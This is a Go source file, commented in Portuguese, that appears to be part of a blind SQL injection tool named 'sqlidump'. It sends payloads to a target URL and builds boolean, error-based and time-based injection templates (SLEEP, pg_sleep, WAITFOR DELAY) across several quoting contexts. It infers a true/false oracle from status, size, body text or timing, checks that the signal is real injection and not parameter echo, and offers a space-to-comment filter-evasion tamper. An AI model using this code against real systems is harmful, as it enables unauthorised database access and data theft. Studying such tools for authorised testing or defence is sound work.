package main

import (
	"bytes"
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"
)

type resposta struct {
	status int
	corpo  []byte
	dur    time.Duration
}

type oraculo struct {
	tipo   string
	status int
	size   int
	texto  string
	tempo  time.Duration
}

func (o *oraculo) descricao() string {
	switch o.tipo {
	case "status":
		return fmt.Sprintf("status HTTP %d", o.status)
	case "size":
		return fmt.Sprintf("corpo com %d byte(s)", o.size)
	case "substr":
		return fmt.Sprintf("corpo contém %q", o.texto)
	case "time":
		return fmt.Sprintf("resposta >= %s", o.tempo)
	}
	return "indefinido"
}

func (o *oraculo) julga(r resposta) bool {
	switch o.tipo {
	case "status":
		return r.status == o.status
	case "size":
		return len(r.corpo) == o.size
	case "substr":
		return bytes.Contains(r.corpo, []byte(o.texto))
	case "time":
		return r.dur >= o.tempo
	}
	return false
}

func (r *runner) manda(ctx context.Context, payload string) (resposta, error) {
	if r.cfg.maxReq > 0 && int(r.reqs.Load()) >= r.cfg.maxReq {
		return resposta{}, errOrcamento
	}

	select {
	case r.sem <- struct{}{}:
	case <-ctx.Done():
		return resposta{}, ctx.Err()
	}
	defer func() { <-r.sem }()

	if r.cfg.delay > 0 {
		select {
		case <-time.After(r.cfg.delay):
		case <-ctx.Done():
			return resposta{}, ctx.Err()
		}
	}

	if r.cfg.tamperComment {
		payload = space2comment(payload)
	}
	valor := payload
	if !r.cfg.semEscape {
		valor = url.QueryEscape(payload)
	}
	alvoURL := strings.ReplaceAll(r.cfg.rawURL, "FUZZ", valor)
	corpo := strings.ReplaceAll(r.cfg.corpo, "FUZZ", valor)

	var ultimoErr error
	for tentativa := 0; tentativa <= r.cfg.tentativas; tentativa++ {
		if tentativa > 0 {
			select {
			case <-time.After(time.Duration(tentativa) * 200 * time.Millisecond):
			case <-ctx.Done():
				return resposta{}, ctx.Err()
			}
		}

		var body io.Reader
		if corpo != "" {
			body = strings.NewReader(corpo)
		}
		req, err := http.NewRequestWithContext(ctx, r.cfg.metodo, alvoURL, body)
		if err != nil {
			return resposta{}, err
		}
		if corpo != "" && req.Header.Get("Content-Type") == "" {
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		}
		for _, h := range r.cfg.cabecalhos {
			p := strings.SplitN(h, ":", 2)
			if len(p) != 2 {
				continue
			}
			nome, val := strings.TrimSpace(p[0]), strings.TrimSpace(p[1])
			if strings.EqualFold(nome, "Host") {
				req.Host = val
				continue
			}
			req.Header.Set(nome, val)
		}
		if r.cfg.cookie != "" {
			req.Header.Set("Cookie", r.cfg.cookie)
		}
		if req.Header.Get("User-Agent") == "" {
			req.Header.Set("User-Agent", "sqlidump/1.0")
		}

		inicio := time.Now()
		r.reqs.Add(1)
		resp, err := r.cli.Do(req)
		if err != nil {
			ultimoErr = err
			r.falhas.Add(1)
			continue
		}
		b, err := io.ReadAll(io.LimitReader(resp.Body, 4<<20))
		resp.Body.Close()
		if err != nil {
			ultimoErr = err
			r.falhas.Add(1)
			continue
		}
		return resposta{status: resp.StatusCode, corpo: b, dur: time.Since(inicio)}, nil
	}
	return resposta{}, ultimoErr
}

func (r *runner) pergunta(ctx context.Context, cond string) (bool, error) {
	resp, err := r.manda(ctx, strings.ReplaceAll(r.tmpl, "{C}", cond))
	if err != nil {
		return false, err
	}
	return r.orc.julga(resp), nil
}

func (r *runner) perguntaPar(ctx context.Context, exprV, exprF string) (bool, error) {
	v, err := r.pergunta(ctx, exprV)
	if err != nil {
		return false, err
	}
	f, err := r.pergunta(ctx, exprF)
	if err != nil {
		return false, err
	}
	return v && !f, nil
}

type candidato struct {
	tmpl  string
	forma string
}

var contextos = []struct{ pre, suf string }{
	{"x'", "-- "},
	{"1", "-- "},
	{`x"`, "-- "},
	{"x')", "-- "},
	{`x")`, "-- "},
}

func montaCandidatos(comTempo bool) []candidato {
	var out []candidato
	for _, c := range contextos {
		out = append(out,
			candidato{fmt.Sprintf("%s OR ({C})%s", c.pre, c.suf), "booleano-or"},
			candidato{fmt.Sprintf("%s AND ({C})%s", c.pre, c.suf), "booleano-and"},
		)
		for _, d := range dialetos {
			out = append(out, candidato{
				fmt.Sprintf("%s OR CASE WHEN ({C}) THEN %s ELSE 0 END%s", c.pre, d.Erro, c.suf),
				"erro-" + d.Nome,
			})
		}
		if comTempo {
			for _, s := range []string{"SLEEP(2)", "pg_sleep(2)", "WAITFOR DELAY '0:0:2'"} {
				out = append(out, candidato{
					fmt.Sprintf("%s OR CASE WHEN ({C}) THEN %s ELSE 0 END%s", c.pre, s, c.suf),
					"tempo",
				})
			}
		}
	}
	return out
}

func exclusiva(a, b []byte) string {
	melhor := ""
	for _, linha := range bytes.Split(a, []byte("\n")) {
		s := strings.TrimSpace(string(linha))
		if len(s) < 8 || len(s) > 120 {
			continue
		}
		if bytes.Contains(b, []byte(s)) {
			continue
		}
		if len(s) > len(melhor) {
			melhor = s
		}
	}
	return melhor
}

func (r *runner) detecta(ctx context.Context) bool {
	cands := montaCandidatos(r.cfg.tempoDetect)
	aviso("[*] detecção: %d candidato(s)\n", len(cands))

	var fallbackTmpl string
	var fallbackOrc *oraculo

	for _, c := range cands {
		r.tmpl = c.tmpl

		rv, err := r.manda(ctx, strings.ReplaceAll(c.tmpl, "{C}", "1=1"))
		if err != nil {
			if err == errOrcamento {
				return false
			}
			continue
		}
		rf, err := r.manda(ctx, strings.ReplaceAll(c.tmpl, "{C}", "1=2"))
		if err != nil {
			continue
		}

		orc := escolheSinal(rv, rf, c.forma == "tempo")
		if orc == nil {
			continue
		}

		rv2, err := r.manda(ctx, strings.ReplaceAll(c.tmpl, "{C}", "2>1"))
		if err != nil {
			continue
		}
		rf2, err := r.manda(ctx, strings.ReplaceAll(c.tmpl, "{C}", "2<1"))
		if err != nil {
			continue
		}
		if !orc.julga(rv2) || orc.julga(rf2) {
			aviso("    %-14s descartado: eco do parâmetro, não injeção\n", c.forma)
			continue
		}

		r.orc = orc
		if fallbackOrc == nil {
			fallbackTmpl, fallbackOrc = c.tmpl, orc
		}

		if ok, expr := r.validaProfundo(ctx); ok {
			aviso("[+] vetor: %s\n    template: %s\n    oráculo:  %s\n    avaliação por linha confirmada com %s\n",
				c.forma, c.tmpl, orc.descricao(), expr)
			return true
		}
		aviso("    %-14s separa 1=1/1=2 mas não avalia por linha (curto-circuito) — segue\n", c.forma)
	}

	if fallbackOrc != nil {
		r.tmpl, r.orc = fallbackTmpl, fallbackOrc
		aviso("[!] nenhum candidato confirmou avaliação por linha; usando %s\n", fallbackTmpl)
		aviso("[!] extração pode sair vazia — confira com -count \"SELECT COUNT(*) FROM <tabela>\"\n")
		return true
	}
	return false
}

func escolheSinal(rv, rf resposta, tempo bool) *oraculo {
	if tempo {
		if rv.dur >= 1500*time.Millisecond && rf.dur < 1200*time.Millisecond {
			return &oraculo{tipo: "time", tempo: 1200 * time.Millisecond}
		}
		return nil
	}
	if rv.status != rf.status {
		return &oraculo{tipo: "status", status: rv.status}
	}
	if len(rv.corpo) != len(rf.corpo) {
		return &oraculo{tipo: "size", size: len(rv.corpo)}
	}
	if !bytes.Equal(rv.corpo, rf.corpo) {
		if s := exclusiva(rv.corpo, rf.corpo); s != "" {
			return &oraculo{tipo: "substr", texto: s}
		}
	}
	return nil
}

var naoDobraveis = []struct{ v, f, nome string }{
	{"(random()*0)=0", "(random()*0)=1", "random()"},
	{"(rand()*0)=0", "(rand()*0)=1", "rand()"},
}

func (r *runner) validaProfundo(ctx context.Context) (bool, string) {
	for _, nd := range naoDobraveis {
		ok, err := r.perguntaPar(ctx, nd.v, nd.f)
		if err != nil {
			return false, ""
		}
		if ok {
			return true, nd.nome
		}
	}
	return false, ""
}

func (r *runner) sanidade(ctx context.Context) error {
	v, err := r.pergunta(ctx, "1=1")
	if err != nil {
		return err
	}
	f, err := r.pergunta(ctx, "1=2")
	if err != nil {
		return err
	}
	if !v || f {
		return fmt.Errorf("oráculo inválido: 1=1 => %v, 1=2 => %v (esperado true/false)", v, f)
	}
	return nil
}

func space2comment(s string) string {
	var b strings.Builder
	inQuote := false
	for i := 0; i < len(s); i++ {
		c := s[i]
		switch {
		case c == '\'':
			b.WriteByte(c)
			if inQuote && i+1 < len(s) && s[i+1] == '\'' {
				b.WriteByte(s[i+1])
				i++
				continue
			}
			inQuote = !inQuote
		case c == ' ' && !inQuote:
			b.WriteString("/**/")
		default:
			b.WriteByte(c)
		}
	}
	return b.String()
}
